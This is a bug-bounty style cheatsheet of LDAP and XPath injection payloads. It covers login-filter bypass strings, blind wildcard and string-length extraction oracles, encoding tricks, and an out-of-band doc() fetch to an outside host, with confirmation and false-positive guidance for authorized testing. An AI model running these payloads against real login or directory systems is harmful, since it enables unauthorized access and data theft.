<!-- Original hiroX cheatsheet. Sources: PayloadsAllTheThings (MIT), Claude-BugHunter (CC BY 4.0). Payload strings preserved; prose original. -->
# LDAP and XPath payload cheatsheet

Two filter languages with the same operator idea: close the current expression and add an always-true clause. LDAP is common in corporate SSO and directory search; XPath is common in XML-backed auth and config. Both fail loudly on unbalanced syntax, so the syntax-error control matters as much as the bypass.

## LDAP injection

### When to use
Look for legacy corporate login pages, employee search, org charts, and address books. Backend tells: `javax.naming.InvalidSearchFilterException`, `Bad search filter`, `LDAP: error code 49`, `jndi`, `ldap_search()`, or `System.DirectoryServices`. A lone `)` that changes the response is the cleanest signal that input reaches the filter unescaped.

### Contexts and signals
| Context | What to try | What proves it |
|---|---|---|
| Login filter `(&(uid=U)(userPassword=P))` | `*)(uid=*))(\|(uid=*` | Authenticated session as another user |
| Username wildcard | `admin*` | Login or result set changes for a valid prefix |
| Directory search filter | `*)(sAMAccountName=*` | More entries than the control query |
| DN concatenation | `,ou=...,dc=...` style injection | Different bind target or error |
| Blind attribute oracle | `admin)(userPassword=bfc*))(\|(uid=*` | Stable true/false response delta |

### Canary
Use a nonexistent account name such as `hxc7391` and a known-true account such as `admin`. The oracle is the pair: a true-shaped payload and a false-shaped payload with `hxc7391` substituted. Never use response length alone; repeat each positive result three times and re-check the false control between rounds.

### Minimal payloads
```
*)(uid=*))(|(uid=*
admin)(!(&(1=0
admin)(!(userPassword=hxc7391))
admin*
(&(sn=administrator)(password=bfc*))     true class
(&(sn=administrator)(password=zzqx*))    false control
*)(ATTRIBUTE=*
```

### Encoding and bypasses
- URL encode syntax: `%28` `%29` `%2a`; JSON-escape when the body is JSON.
- NUL truncation (`%00`) can cut a trailing password clause on C-backed servers.
- Balance the full filter, not just your payload: count `(` minus `)` after the app appends its own clauses.
- Search-filter injection and DN injection are different bugs; `*` is a wildcard only in the former.
- Try both form and JSON bodies; parameter names and bracket notation differ per framework.
- For blind extraction use prefix wildcards (`bfc*`) and a boolean oracle, not error text.

### Confirmation
An auth bypass must return a real authenticated session and access to a post-login resource, while the same request with one parenthesis removed returns a filter syntax error. The false-class payload must fail. For blind exfil, the recovered value must be stable across repeats and validated by a direct lookup or by logging in with it. Against Active Directory, `unicodePwd` is write-only: prove enumeration via `sAMAccountName`, `memberOf`, or secrets in `description`, never AD hash extraction.

### False positives and traps
- A 500 filter error is not a bypass; it means your parentheses are wrong.
- If true and false payloads both "succeed", the endpoint is broken, not injectable.
- Response length jitter from the injected character itself is the top blind-oracle false positive.
- WAF blocks can look identical to a true result; confirm the false control after each round.
- Conflating AD with OpenLDAP leads to impossible hash-exfil claims.
- A directory returning the same count for every prefix has no wildcard oracle.

## XPath injection

### When to use
Suspect XPath when auth or search reads an XML document, config store, or SAML-adjacent data. Error strings such as `XPathException`, `Invalid expression`, or `xmlXPathEval` are direct tells. The query shape often looks like `//user[name/text()='U' and password/text()='P']`.

### Contexts and signals
| Context | What to try | What proves it |
|---|---|---|
| Login predicate | `' or '1'='1` | Authenticated session as the first user |
| Empty-string test | `' or ''='` | Same bypass with balanced quotes |
| Node discovery | `*[contains(name(),'pass')]` | Different node list or error |
| Union-style dump | `x'] \| //user/* \| //user[name()='x` | All user nodes returned |
| Blind length oracle | `' and string-length(account)=N and '1'='1` | True/false response difference |

### Canary
Use `hxc7391` as the never-matching value in the false control: `' and 'hxc7391'='hxc7391` versus `' and 'hxc7391'='zzqx7391`. Keep quotes and brackets balanced; XPath has no comment syntax to absorb trailing input.

### Minimal payloads
```
' or '1'='1
' or ''='
x' or 1=1 or 'x'='y
')] | //user/*[contains(*,'
' and count(/*)=1 and '1'='1
substring(//user[userid=5]/username,2,1)='a'
```

### Encoding and bypasses
- URL encode quotes and brackets; try both single and double quote contexts.
- If one quote style is filtered, switch the surrounding predicate style.
- Use `contains()` and `starts-with()` for blind extraction when equality is filtered.
- OOB: `doc('//10.10.10.10/SHARE')` or an external entity can confirm a server-side fetch when in scope.
- No comment syntax exists, so every payload must leave the expression balanced.
- Boolean extraction needs a stable true/false pair, not an absolute response size.

### Confirmation
The bypass must log in to a real account context, not just return a different error page. The false control must fail, and the same payload with an unbalanced quote must produce a syntax error. For blind extraction, recovered characters must repeat and reconstruct a value you can verify.

### False positives and traps
- A different error page is not authentication.
- Unbalanced quotes commonly produce a 500 that looks like a hit.
- XPath `1=1` in a non-boolean context can return nodes without granting access.
- Reflected input in an error message is not execution.
- Do not claim SQL-style comment truncation; XPath has none.

## Write-back
```
hx coverage set --class ldap --shape 'auth-filter-bypass' --identity <identity> \
  --verdict tested|blocked|not_applicable|partial --evidence '<path>' --note '<what died>'
```
New endpoint: `hx op add --method POST --url '<url>' --auth <identity>`. Confirmed Medium or above: `hx finding add --title '<title>' --severity <sev> --class ldap --asset <asset>` then `hx report new --finding <F-ID>`.
